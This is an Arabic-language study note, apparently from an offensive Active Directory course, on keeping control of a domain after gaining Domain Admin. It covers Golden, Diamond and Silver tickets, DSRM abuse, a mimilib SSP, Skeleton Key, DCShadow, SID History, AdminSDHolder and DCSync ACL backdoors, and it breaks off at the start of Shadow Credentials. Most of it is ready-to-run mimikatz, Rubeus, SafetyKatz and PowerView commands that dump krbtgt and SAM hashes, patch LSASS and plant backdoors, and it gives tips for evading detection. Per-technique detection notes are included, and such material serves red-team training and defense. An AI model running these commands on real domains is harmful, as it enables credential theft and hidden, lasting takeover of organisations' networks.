# 👑 Active Directory – Domain Persistence

> 📝 نوتة تقنيات الـ Persistence في Active Directory: إزاي تحافظ على سيطرتك على الدومين **بعد** ما توصل Domain Admin / DA. كل تقنية معاها شرح بالعربي، الأوامر، الأدوات (بادج GitHub)، ومدة بقائها والكشف عنها.
> ⚠️ كل التقنيات دي بتفترض إنك **already معاك صلاحيات عالية** (Domain Admin أو وصول للـ DC). دي persistence مش privilege escalation.
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.
> 💡 الرسومات المكتوبة `mermaid`: في Notion دوس على الـ block واختار **Preview**.

---

# 🧭 0. فكرة الـ Persistence و"الذهب"

```mermaid
flowchart TD
    DA[Domain Admin / وصول للـ DC] --> SECRET{أنهي سر تسرقه؟}
    SECRET -->|krbtgt hash/AES| GT[Golden Ticket<br/>تزوّر أي TGT]
    SECRET -->|service/computer hash| ST[Silver Ticket<br/>تزوّر TGS لخدمة]
    SECRET -->|CA private key| GC[Golden Certificate<br/>تزوّر شهادات]
    SECRET -->|KDS root key| GG[Golden gMSA<br/>تحسب باسوردات gMSA]
    SECRET -->|DSRM hash| DSRM[DSRM Admin<br/>PTH للـ DC]
    DA --> ACL[ACL Backdoors<br/>AdminSDHolder / DCSync]
    DA --> KEY[msDS-KeyCredentialLink<br/>Shadow Credentials]
    DA --> LSASS[Skeleton Key / SSP<br/>في ذاكرة الـ DC]
```

📌 **الفكرة الأساسية:** كل تقنيات الـ Golden/Silver/Certificate/gMSA بتعتمد على سرقة **سر طويل العمر** (long-term secret) من الدومين. السر ده بيفضل صالح لحد ما **يتغيّر**، وأغلب الأسرار دي نادرًا ما بتتغيّر (`krbtgt`، الـ CA key، الـ KDS root key، DSRM) — عشان كده الـ persistence بتفضل شغالة شهور وسنين.

## 🔑 مقارنة قوة الـ Persistence

| التقنية | السر المطلوب | مدة البقاء | الكشف |
|---|---|---|---|
| **DPAPI Domain Backup Key** | الـ backup key | ☠️ لا بتتغيّر أبدًا عمليًا | صعب جدًا |
| **Golden gMSA** | KDS root key | ☠️ مفيش طريقة معروفة لتدويره | صعب |
| **Golden Certificate** | CA private key | 🔥🔥🔥🔥🔥 (لحد ما الـ CA يتجدد، سنين) | متوسط (ADCS logs) |
| **DSRM** | DSRM hash | 🔥🔥🔥🔥🔥 (نادرًا بيتغيّر) | registry key alert |
| **Golden Ticket** | krbtgt hash/AES | 🔥🔥🔥🔥 (لحد ما krbtgt يتغيّر **مرتين**) | متوسط (Kerberos anomalies) |
| **AdminSDHolder / ACL** | — (تعديل دائم) | 🔥🔥🔥🔥 (لحد ما يتصلح يدوي) | ACL monitoring |
| **Shadow Credentials** | Write على الهدف | 🔥🔥🔥 (لحد ما المفتاح يتشال) | KeyCredentialLink audit |
| **Silver Ticket** | service/machine hash | 🔥🔥 (لحد ما باسورد الخدمة يتغيّر) | صعب (مفيش DC traffic) |
| **Skeleton Key** | — (في LSASS) | 🔥 (بيختفي مع reboot الـ DC) | LSASS / patch alert |

---

# 1️⃣ Golden Ticket

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## الفكرة

الـ **Golden Ticket** هو **TGT مزوّر** (Ticket-Granting Ticket). الـ TGT بيتشفّر ويتوقّع بمفتاح حساب **`krbtgt`**. طول ما إنت معاك الـ hash بتاع `krbtgt`، تقدر تعمل TGT **من الصفر** لأي يوزر (حتى يوزر مش موجود)، بأي صلاحيات، وتدخل بيه على أي خدمة في الدومين. الـ DC بيثق في أي TGT متشفّر صح بمفتاح `krbtgt` من غير ما يسأل.

## المتطلبات

- **اسم الدومين:** `(Get-ADDomain).DNSRoot`
- **Domain SID:** `(Get-ADDomain).DomainSID.Value`
- **hash بتاع `krbtgt`** (NTLM/RC4 أو AES) — بتجيبه بـ DCSync أو من الـ DC.
- **اليوزر اللي هتنتحله** (غالبًا Administrator).

```powershell
# جيب hash الـ krbtgt بـ DCSync
Invoke-Mimikatz -Command '"lsadump::dcsync /user:<domain>\krbtgt"'
```

## mimikatz

```text
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-<DOMAIN_SID> /krbtgt:<NTLM_HASH> /ptt

# بتحكم كامل في خصائص التذكرة
kerberos::golden /user:Administrator /domain:wargrey.mon /sid:S-1-5-21-<DOMAIN_SID> /krbtgt:<NTLM_HASH> /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
```

📌 **شرح الـ options:**
- `/user`: اسم اليوزر اللي التذكرة هتتعمل باسمه.
- `/sid`: الـ Domain SID.
- `/krbtgt`: الـ RC4 (NTLM) hash بتاع krbtgt. (أو `/aes256` للمفتاح الأقوى).
- `/id:500`: الـ RID (500 = Administrator).
- `/groups:512`: الـ RIDs بتاعة الجروبات (512 = Domain Admins).
- `/startoffset:0 /endin:600 /renewmax:10080`: التذكرة تبدأ دلوقتي، صالحة 600 دقيقة، تتجدد لـ 7 أيام.
- `/ptt`: **Pass-The-Ticket** — يحقن التذكرة في الـ session الحالية على طول.

🕵️ **OPSEC:** الافتراضي بيعمل تذاكر بعمر **10 سنين** = راية حمراء واضحة. **خلي العمر طبيعي** (`/endin:600 /renewmax:10080`). استخدم **AES256** (`/aes256`) بدل RC4 عشان ماتعملش "encryption downgrade" اللي MDI بيكشفه. غيّر الـ `/startoffset` ماينفعش.

## Rubeus

```text
Rubeus.exe golden /aes256:<AES256_KEY> /sid:S-1-5-21-<DOMAIN_SID> /user:Administrator /ldap /printcmd
```

📌 **الشرح:** `/ldap` بيخلي Rubeus يسأل الـ DC عن القيم الحقيقية (flags، groups، pgid، netbios) بتاعة اليوزر عشان التذكرة تبقى **شبه الحقيقية بالظبط** — أكثر شبهًا بالواقع (أهدى). بيبعت 3 استعلامات LDAP:
1. flags بتاعة اليوزر في `/user`.
2. `/groups` و `/pgid` و `/minpassage` و `/maxpassage`.
3. الـ netbios بتاع الدومين الحالي.

⚠️ لو جمعت القيم دي قبل كده، حطها يدوي في الأمر بدل `/ldap` (أهدى شوية — استعلامات LDAP أقل). `/printcmd` بيطبع الأمر الجاهز من غير ما يعمل التذكرة.

## من غير ملفات (via loader / BetterSafetyKatz)

```text
BetterSafetyKatz.exe "kerberos::golden /User:Administrator /domain:us.techcorp.local /sid:S-1-5-21-<DOMAIN_SID> /krbtgt:<NTLM_HASH> /startoffset:0 /endin:600 /renewmax:10080 /ptt" "exit"
```

🕵️ **الكشف:** TGT بعمر غريب، encryption downgrade لـ RC4، أو تذكرة ليوزر مش موجود — كلها MDI بيكشفها. الـ **Event 4769** (TGS request) من غير **4768** (TGT request) مقابل ليه = مؤشر Golden Ticket.

---

# 2️⃣ Diamond Ticket

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## الفكرة

الفرق عن الـ Golden:
- **Golden Ticket** = **تزوير** TGT من الصفر (مفيش طلب TGT حقيقي اتبعت للـ DC أصلًا).
- **Diamond Ticket** = **تعديل** TGT حقيقي: بتطلب TGT عادي من الـ DC، بتفكّه بمفتاح `krbtgt` (AES)، بتعدّل محتواه (الجروبات، اليوزر)، وتعيد تشفيره.

```mermaid
flowchart LR
    REQ[تطلب TGT حقيقي من الـ DC] --> DEC[تفكّه بمفتاح krbtgt AES]
    DEC --> MOD[تعدّل PAC<br/>جروبات / يوزر]
    MOD --> ENC[تعيد تشفيره بمفتاح krbtgt]
    ENC --> USE[TGT شبه حقيقي 100%]
```

📌 **ليه أهدى (OPSEC)؟**
- **أوقات التذكرة حقيقية** لأنها TGT أصلي صادر من الـ DC (مش قيم مزوّرة ممكن تبان غلط).
- فيه **طلب TGT حقيقي (4768)** مقابل لطلبات الـ TGS، فمفيش "TGS من غير TGT" اللي بيكشف الـ Golden.

## المتطلبات

- **AES 256/128 key** بتاع `krbtgt` (أو RC4/AES بتاع اليوزر نفسه).
- يوزر للانتحال، اسم الدومين، اسم الـ DC.

## Rubeus

```text
# بـ credentials يوزر عادي
Rubeus.exe diamond /krbkey:<AES256_KEY> /user:studentx /password:StudentxPassword /enctype:aes /ticketuser:administrator /ticketuserid:500 /groups:512 /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /createnetonly:C:\Windows\System32\cmd.exe /show /ptt

# باستخدام /tgtdeleg بدل الـ credentials (لو معاك session كيوزر دومين)
Rubeus.exe diamond /krbkey:<AES256_KEY> /tgtdeleg /enctype:aes /ticketuser:administrator /ticketuserid:500 /groups:512 /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

📌 **شرح الـ options:**
- `/krbkey`: مفتاح AES بتاع `krbtgt`.
- `/user` + `/password`: حساب حقيقي بيطلب بيه الـ TGT الأصلي.
- `/tgtdeleg`: بديل للـ credentials — بياخد TGT للـ session الحالية بخدعة الـ delegation.
- `/ticketuser` + `/ticketuserid`: اليوزر اللي هتنتحله في التذكرة المعدّلة.
- `/createnetonly`: بيعمل process مخفي (`logon type 9`) يحط التذكرة فيه من غير ما يأثر على الـ session بتاعتك.

🕵️ **OPSEC:** 🟢 أهدى من Golden Ticket بوضوح. لسه محتاج مفتاح `krbtgt`.

📌 **ليه أهدى؟ (ملخّص الكورس):**
- Golden = **تزوير** TGT، Diamond = **تعديل** TGT حقيقي ← أوقات التذكرة (start / end / renew) **حقيقية** لأن الـ DC هو اللي أصدرها.
- في الـ Golden مفيش **AS-REQ** (طلب TGT) مقابل طلبات الـ TGS لأن التذكرة اتزوّرت offline — ده بالظبط اللي بيتكشف. في الـ Diamond فيه طلب TGT حقيقي في الـ logs.

---

# 3️⃣ Silver Ticket

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## الفكرة

الـ **Silver Ticket** هو **TGS مزوّر** (Service Ticket) لخدمة معيّنة على سيرفر معيّن. بيتشفّر بـ hash بتاع **حساب الخدمة** (أو حساب الجهاز) مش `krbtgt`. يعني مداه **محدود بخدمة واحدة على سيرفر واحد**، بس ميزته إنه **مش بيكلّم الـ DC خالص** (التذكرة بتتقدّم للخدمة مباشرةً) ← صعب جدًا في الكشف.

| | Golden | Silver |
|---|---|---|
| النوع | TGT مزوّر | TGS مزوّر |
| المفتاح | `krbtgt` | حساب الخدمة / الجهاز |
| المدى | كل الدومين | خدمة واحدة على سيرفر واحد |
| بيكلّم الـ DC؟ | أيوه | ❌ لأ (أهدى) |

## المتطلبات

- **hash حساب الخدمة** (أو **NTLM hash بتاع الجهاز** لو الخدمة شغالة كـ machine account).
- **Domain SID**.
- **SPN** الخدمة (أو hostname الجهاز).
- اليوزر اللي هتنتحله.

```powershell
# جيب NTLM hash بتاع الجهاز
Invoke-Mimikatz -Command '"lsadump::lsa /patch"'
```

## Rubeus

```text
Rubeus.exe silver /service:MSSQLSvc/pdc.wargrey.mon:1433 /rc4:<NTLM_HASH> /sid:S-1-5-21-<DOMAIN_SID> /user:Administrator /domain:wargrey.mon /ptt

Rubeus.exe silver /service:http/dcorp-dc.dollarcorp.moneycorp.local /rc4:<NTLM_HASH> /sid:S-1-5-21-<DOMAIN_SID> /user:Administrator /domain:dollarcorp.moneycorp.local /ldap /ptt
```

## mimikatz

```text
kerberos::golden /user:Administrator /rc4:<NTLM_HASH> /sid:S-1-5-21-<DOMAIN_SID> /target:dcorp-dc.dollarcorp.moneycorp.local /domain:dollarcorp.moneycorp.local /service:HOST /ptt
```

📌 **الشرح:** في mimikatz بتستخدم نفس أمر `kerberos::golden` بس بتضيف `/target` (السيرفر) و `/service` (نوع الخدمة) و `/rc4` (hash الجهاز/الخدمة) — فيطلّع silver بدل golden.

📌 **أنهي خدمة تستهدف؟** حسب اللي عايز تعمله:
- `CIFS` → وصول للملفات والـ shares.
- `HOST` → تشغيل أوامر / scheduled tasks.
- `HOST` + `RPCSS` → WMI.
- `HTTP` → WinRM / PowerShell Remoting (+ `WSMAN` أحيانًا).
- `LDAP` → DCSync (لو السيرفر DC).
- `MSSQLSvc` → دخول SQL Server.

🕵️ **OPSEC:** 🟢🟢 أهدى تقنية tickets لأنها مش بتكلّم الـ DC. عيبها إن مداها محدود. لو استهدفت `LDAP` على الـ DC تقدر تعمل DCSync بيها.

---

# 4️⃣ DSRM (Directory Services Restore Mode)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSafetyKatz-181717?logo=github)](https://github.com/GhostPack/SafetyKatz)

## الفكرة

**DSRM** هو وضع إقلاع خاص للـ DC بيُستخدم لما خدمة AD تفشل. كل DC فيه **Local Administrator** اسمه "Administrator" باسورده هو **الـ DSRM password** (اللي بتتحدد وقت ترقية السيرفر لـ DC أو بـ `ntdsutil`). الحساب ده:
- **محلي** على الـ DC (مش حساب دومين) ← الـ hash بتاعه في الـ **SAM** مش NTDS.
- **نادرًا ما بيتغيّر** باسورده ← persistence ممتازة.
- أطول عمرًا من `krbtgt` من حيث الإهمال (أطول منه بس الـ **DPAPI Domain Backup Keys**).

![DSRM password أثناء ترقية السيرفر لـ DC](images/4.png)
*الـ DSRM password بيتحدد مرة واحدة وقت ترقية السيرفر لـ Domain Controller (أو بـ `ntdsutil`)، وغالبًا بيتنسي ومبيتغيّرش ← ده اللي بيخلّيه persistence قوية.*

## خطوات الاستغلال

```mermaid
flowchart TD
    A[1. امتلاك Domain Admin] --> B[2. استخرج DSRM hash من SAM على الـ DC]
    B --> C[3. عدّل Registry: DsrmAdminLogonBehavior = 2]
    C --> D[4. Pass-the-Hash بحساب DSRM على الـ DC]
    D --> E[Shell على الـ DC]
```

### 1) استخرج الـ DSRM hash (محتاج DA)

```text
SafetyKatz.exe "token::elevate" "lsadump::sam" "exit"
```

📌 **الشرح:** بيقرا الـ **SAM** المحلي بتاع الـ DC. أول entry للـ "Administrator" هو الـ DSRM hash — **مختلف تمامًا** عن hash الـ Domain Administrator.

### 2) عدّل الـ Registry (النقطة الحرجة 🚨)

```powershell
winrs -r:dcorp-dc cmd
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v "DsrmAdminLogonBehavior" /t REG_DWORD /d 2 /f
```

📌 **الشرح:** افتراضيًا حساب DSRM **ممنوع من الـ network logon** (مصمّم للـ console بس). القيمة `2` بتسمح له يعمل network logon بالـ hash. ⚠️ **أي تعديل على المفتاح ده = حادثة أمنية واضحة** (Blue Team بيعمل alert عليه).

### 3) Pass-the-Hash

```text
SafetyKatz.exe "sekurlsa::pth /domain:dcorp-dc /user:Administrator /ntlm:<NTLM_HASH> /run:powershell.exe"
```

📌 **مهم:**
- بنحدد **اسم الـ DC** (`/domain:dcorp-dc`) مش اسم الدومين، لأنه حساب **محلي**.
- Kerberos مبيدعمش IP ← لو هتستخدم IP لازم تضيف الـ DC لـ TrustedHosts وتستخدم NTLM.

```powershell
Set-Item WSMan:\localhost\Client\TrustedHosts -Value "172.16.2.1" -Force
Enter-PSSession -ComputerName 172.16.2.1 -Authentication NegotiateWithImplicitCredential
```

🕵️ **الكشف:** راقب تعديل `DsrmAdminLogonBehavior`، وأي NTLM auth للـ DC، وقراءة الـ SAM على الـ DC. امنع NTLM لو تقدر، ودوّر الـ DSRM password يدوي كل فترة.

---

# 5️⃣ Custom SSP (Security Support Provider)

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## الفكرة

الـ **SSP** هو DLL بتوفّر طريقة للتطبيق إنه يعمل authentication من غير ما يعرف تفاصيل البروتوكول. أمثلة من مايكروسوفت: NTLM، Kerberos، WDigest، CredSSP. mimikatz معاه SSP خاص بيه (**`mimilib.dll`**) بيسجّل **كل** الـ logons المحلية — بما فيها باسوردات حسابات الخدمات والأجهزة — **clear text** على السيرفر.

## الطريقة 1: Drop DLL + Registry

```powershell
Copy-Item .\mimilib.dll C:\Windows\System32\
$packages = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig\" -Name 'Security Packages' | select -ExpandProperty 'Security Packages'
$packages += "mimilib"
Set-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig\" -Name 'Security Packages' -Value $packages
Set-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\" -Name 'Security Packages' -Value $packages
```

📌 **الشرح:** بتحط `mimilib.dll` في System32 وتضيفها لقائمة الـ Security Packages. بعد **reboot** LSASS بيحمّلها، وتبدأ تسجّل. دي الطريقة الأثبت (بتعيش بعد الـ reboot).

## الطريقة 2: Inject في LSASS (في الذاكرة)

```text
SafetyKatz.exe -Command '"misc::memssp"'
```

📌 **الشرح:** بيحقن الـ SSP مباشرةً في LSASS من غير ما يكتب DLL على الديسك ولا يحتاج reboot. ⚠️ مش ثابت قوي مع Server 2019 / 2022، وبيختفي مع الـ reboot.

📌 **النتيجة:** كل الـ logons المحلية على الـ DC بتتسجّل في:

```text
C:\Windows\System32\mimilsa.log
```

🕵️ **الكشف:** راقب التعديل على مفتاح `Security Packages`، وأي DLL جديدة بتتحمّل في LSASS، ووجود `mimilsa.log`.

---

# 6️⃣ Skeleton Key

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## الفكرة

بيعمل patch لـ **LSASS على الـ DC** في الذاكرة بحيث يقبل **باسورد ماستر واحد** (`mimikatz` افتراضيًا) لـ **أي** حساب في الدومين — **من غير ما يغيّر الباسوردات الأصلية** (اليوزر لسه يقدر يدخل بباسورده العادي، وإنت تدخل بالماستر).

![Skeleton Key – باسورد ماستر في ذاكرة الـ DC](images/diag-skeleton-key.png)
*(1) `misc::skeleton` بيعمل patch لـ LSASS على الـ DC ← (2) الباسورد الحقيقي لسه شغال فمحدش بياخد باله ← (3-4) أي حساب يدخل بالباسورد `mimikatz` ← (5) أول reboot للـ DC الـ patch بيروح.*

```text
SafetyKatz.exe "privilege::debug" "misc::skeleton" "exit"
```

📌 **الاستخدام بعد كده:** تقدر تدخل بأي يوزر بالباسورد `mimikatz`:

```powershell
Enter-PSSession -ComputerName dcorp-dc -Credential dcorp\Administrator
# الباسورد: mimikatz
```

🕵️ **OPSEC / البقاء:** 🔥 الأضعف في البقاء — بيعيش في **ذاكرة LSASS بس**، فأول reboot للـ DC بيختفي. كمان بيقع لو **Credential Guard / LSA Protection (RunAsPPL)** شغّال (محتاج تتخطاه بـ driver). بيدعم بس حسابات الـ RC4/DES افتراضيًا (الـ AES بيقع).

⚠️ **من الكورس:** Skeleton Key **مش OPSEC safe**، ومعروف إنه **بيعمل مشاكل مع AD CS**. ممكن يتحقن ريموت على DC معيّن (محتاج DA):

```text
SafetyKatz.exe '"privilege::debug" "misc::skeleton"' -ComputerName dcorp-dc.dollarcorp.moneycorp.local
```

---

# 7️⃣ DCShadow

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## الفكرة

بيسجّل جهاز إنت متحكم فيه كـ **Domain Controller مزيّف** مؤقتًا، ويستخدم **replication** عشان يدفع تعديلات على AD (زي إضافة SID History، تغيير ACL، تعديل `primaryGroupID`) **من غير ما تعدّي على الـ DC الحقيقي بشكل عادي** — فبتتخطى أغلب الـ logging اللي على التعديلات المباشرة.

![DCShadow – DC مزيّف بيدفع تعديلات](images/diag-dcshadow.png)
*(1) mimikatz كـ SYSTEM بيجهّز التعديل ويستنى كـ DC مزيّف ← (2) بيسجّل `nTDSDSA` وSPNs مؤقتة في الـ Configuration partition ← (3) `/push` ← (4) الـ DC الحقيقي بيسحب التعديل بالـ replication العادي ← (5) التعديل بيتطبّق **من غير Event 5136** على الـ DC ← (6) الكائنات المؤقتة بتتمسح.*

```text
# Terminal 1 (كـ SYSTEM): بيبدأ الـ DC المزيّف
mimikatz # !+
mimikatz # !processtoken
mimikatz # lsadump::dcshadow /object:<target-user> /attribute:sidHistory /value:S-1-5-21-...-519

# Terminal 2 (كـ Domain Admin): بيدفع (push) التعديل
mimikatz # lsadump::dcshadow /push
```

📌 **الشرح:** محتاج صلاحيات عالية (DA أو ما يعادلها). بيعمل التعديل عن طريق الـ replication protocol نفسه اللي بيستخدمه الـ DCs مع بعض، فالتعديل بيبان كأنه جاي من DC شرعي — أهدى بكتير من تعديل مباشر.
🕵️ **الكشف:** راقب تسجيل أجهزة جديدة كـ DC (تغييرات في `Configuration` partition)، و replication من مصادر مش معروفة.

> 🧪 **مثال تطبيقي: Domain Admin من غير ما تظهر في `member`**
> معانا DA مؤقت وعايزين باب خلفي هادي. من جهازنا كـ SYSTEM: `lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:512`، وفي terminal تاني كـ DA: `lsadump::dcshadow /push` ← الـ primary group بتاع `student1` بقى **Domain Admins** (RID 512). العضوية دي **مش بتظهر في الـ `member` attribute** بتاع الجروب، والتعديل جه بالـ replication فمفيش 5136 على الـ DC. 💡 للكشف: `Get-ADUser -Filter {primaryGroupID -ne 513}`.

---

# 8️⃣ SID History

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## الفكرة

خاصية **`sidHistory`** أصلها ليجيتيميت (بتستخدم في الـ migrations عشان اليوزر يحتفظ بصلاحياته القديمة). كـ persistence: بتضيف **SID بتاع Domain Admins / Enterprise Admins** للـ `sidHistory` بتاع يوزر عادي تتحكم فيه ← اليوزر ده بياخد صلاحيات الجروبات دي **من غير ما يكون عضو فيها** (مش بيظهر في `Get-ADGroupMember 'Domain Admins'`).

![SID History – يوزر عادي شايل SID الـ Domain Admins](images/diag-sid-history.png)
*(1) مرة واحدة كـ DA: `-512` (أو `-519`) يتضاف لـ `sidHistory` بتاع `student1` ← (2-3) أي logon بعد كده الـ TGT بيشيل الـ SID ده في **ExtraSids** جوه الـ PAC ← (4) أي resource بيشوفه كـ Domain Admin.*

```text
# عن طريق DCShadow (أهدى)
mimikatz # lsadump::dcshadow /object:student1 /attribute:sidHistory /value:S-1-5-21-...-512

# أو بـ mimikatz sid::patch + sid::add (على نسخ قديمة)
mimikatz # sid::add /sam:student1 /new:S-1-5-21-...-519
```

📌 **الشرح:** `-519` = Enterprise Admins، `-512` = Domain Admins. بعد الإضافة، أي تذكرة لليوزر ده بتشيل الـ SIDs دي في الـ PAC ← صلاحيات كاملة.
🕵️ **الكشف:** `Get-ADUser -LDAPFilter '(sidHistory=*)' -Properties sidHistory` — أي يوزر عادي عنده sidHistory لجروب مميز = مريب جدًا.

---

# 9️⃣ AdminSDHolder

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)
[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2FRACE-181717?logo=github)](https://github.com/samratashok/RACE)

## الفكرة

**AdminSDHolder** هو object في الـ System container بيخزّن **قالب الصلاحيات (ACL template)** للجروبات المحمية (Protected Groups) زي Domain Admins و Enterprise Admins و Administrators و Backup Operators. عملية اسمها **SDProp** بتشتغل **كل ساعة** وبتقارن الـ ACL بتاع الجروبات المحمية بالـ ACL بتاع AdminSDHolder، وأي فرق **بتكتبه فوق**.

```mermaid
flowchart LR
    A[DA: ضيف نفسك FullControl<br/>على AdminSDHolder ACL] --> B[SDProp يشتغل كل ساعة]
    B --> C[بينسخ الـ ACL على<br/>Domain Admins وكل جروب محمي]
    C --> D[إنت معاك FullControl على Domain Admins<br/>من غير ما تكون عضو فيه]
```

📌 **ليه خطير؟** حتى لو الـ admin شال صلاحياتك من جروب Domain Admins، SDProp هيرجّعها خلال ساعة من AdminSDHolder — persistence بتصلّح نفسها.

## الاستغلال (كـ Domain Admin)

### إضافة FullControl

```powershell
# PowerView
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=dollarcorp,DC=moneycorp,DC=local' -PrincipalIdentity student1 -Rights All -Verbose

# RACE + AD Module
Set-DCPermissions -Method AdminSDHolder -SAMAccountName student1 -Right GenericAll -DistinguishedName 'CN=AdminSDHolder,CN=System,DC=dollarcorp,DC=moneycorp,DC=local' -Verbose
```

### أو صلاحيات أضيق (أهدى)

```powershell
# ResetPassword بس
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,...' -PrincipalIdentity student1 -Rights ResetPassword -Verbose
# WriteMembers بس
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,...' -PrincipalIdentity student1 -Rights WriteMembers -Verbose
```

### شغّل SDProp يدوي (بدل ما تستنى ساعة)

```powershell
Invoke-SDPropagator -timeoutMinutes 1 -showProgress -Verbose
Invoke-SDPropagator -taskname FixUpInheritance -timeoutMinutes 1 -showProgress -Verbose   # لـ ما قبل Server 2008
```

### اتأكد إن الصلاحية اتطبّقت

```powershell
# PowerView
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID student1)}

# AD Module
(Get-Acl -Path 'AD:\CN=Domain Admins,CN=Users,DC=dollarcorp,DC=moneycorp,DC=local').Access | ?{$_.IdentityReference -match 'student1'}
```

### استغلّ الصلاحية

```powershell
# FullControl / WriteMembers → ضيف نفسك لـ Domain Admins
Add-DomainGroupMember -Identity 'Domain Admins' -Members student1 -Verbose
Add-ADGroupMember -Identity 'Domain Admins' -Members student1

# ResetPassword → غيّر باسورد أي أدمن
Set-ADAccountPassword -Identity <admin> -NewPassword (ConvertTo-SecureString "<new>" -AsPlainText -Force) -Reset
```

🕵️ **الكشف:** راقب الـ ACL بتاع AdminSDHolder (المفروض يفضل default). دوّر على اليوزرز اللي `adminCount=1`:

```powershell
Get-ADObject -LDAPFilter "(&(admincount=1)(|(objectcategory=person)(objectcategory=group)))" -Properties MemberOf,Created,Modified,AdminCount
```

> 🧪 **مثال تطبيقي: الصلاحية بترجع لوحدها**
> كـ DA ضفنا `studentx` بـ **FullControl** على `CN=AdminSDHolder,CN=System` ← `Invoke-SDPropagator` (أو استنينا ساعة) ← الـ ACE اتنسخ على **Domain Admins** و **Administrators** وباقي الـ protected groups. الـ blue team شالونا من Domain Admins **وشالوا الـ ACE من على الجروب نفسه** ← بعد أقل من ساعة SDProp رجّعه تاني ← `Add-DomainGroupMember -Identity 'Domain Admins' -Members studentx` ✅. الحل الوحيد إنهم يلاقوا الـ ACE على **AdminSDHolder نفسه**.

---

# 🔟 ACL Backdoors على الـ Domain Root (DCSync Persistence)

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

## الفكرة

بدل ما تفضل Domain Admin (واضح)، بتدّي يوزر عادي صلاحيات **DCSync** على الـ domain root. اليوزر ده يقدر بعدها يسحب hashes أي حد (بما فيهم krbtgt) في أي وقت من غير ما يكون في أي جروب مميز.

![DCSync rights كـ backdoor على الـ domain root](images/diag-dcsync-acl.png)
*(1) مرة واحدة كـ DA: 3 ACEs لـ `studentx` على الـ domain root (`Get-Changes` و `Get-Changes-All` و `In-Filtered-Set`) ← (2) حتى لو خسرنا الـ DA الـ ACEs فاضلة ← (3-4) `studentx` يعمل DCSync لـ krbtgt في أي وقت.*

## إضافة صلاحيات DCSync

```powershell
# PowerView
Add-DomainObjectAcl -TargetIdentity 'DC=dollarcorp,DC=moneycorp,DC=local' -PrincipalIdentity student1 -Rights DCSync -PrincipalDomain dollarcorp.moneycorp.local -TargetDomain dollarcorp.moneycorp.local -Verbose

# AD Module + RACE
Set-ADACL -SamAccountName student1 -DistinguishedName 'DC=dollarcorp,DC=moneycorp,DC=local' -GUIDRight DCSync -Verbose
```

📌 **الشرح:** `-Rights DCSync` بيضيف الـ 3 صلاحيات المطلوبة: **Replicating Directory Changes**، **Replicating Directory Changes All**، و **Replicating Directory Changes In Filtered Set**. أي يوزر معاه الاتنين الأولين يقدر يعمل DCSync.

## اتأكد وشغّل DCSync

```powershell
# اتأكد إن اليوزر معاه الصلاحية
Get-ObjectAcl -DistinguishedName "DC=dollarcorp,DC=moneycorp,DC=local" -ResolveGUIDs | ?{($_.IdentityReference -match "student1") -and (($_.ObjectType -match 'replication') -or ($_.ActiveDirectoryRights -match 'GenericAll'))}

# نفّذ DCSync
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\Administrator"'
```

🕵️ **الكشف:** 🔴 الـ DCSync نفسه = DsReplicaGetChanges من IP مش DC = MDI بيكشفه كـ "Suspicious replication". راقب أي إضافة لصلاحيات replication على الـ domain root.

---

# 1️⃣1️⃣ Shadow Credentials (msDS-KeyCredentialLink)

[![GitHub](https://img.shields.io/badge/GitHub-eladshamir%2FWhisker-181717?logo=github)](https://github.com/eladshamir/Whisker)
[![GitHub](https://img.shields.io/badge/GitHub-ShutdownRepo%2FpyWhisker-181717?logo=github)](https://github.com/ShutdownRepo/pywhisker)
[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)

## الفكرة

خاصية **`msDS-KeyCredentialLink`** بتخزّن مفاتيح عامة (public keys) للـ **Passwordless / WHfB authentication**. لو معاك **Write** على يوزر أو جهاز، تقدر تحقن **public key** بتاعك في الخاصية دي ← بعدها تعمل authentication كـ **PKINIT** (شهادة) باسم الهدف من غير ما تعرف باسورده، وتطلّع الـ NT hash بتاعه كمان.

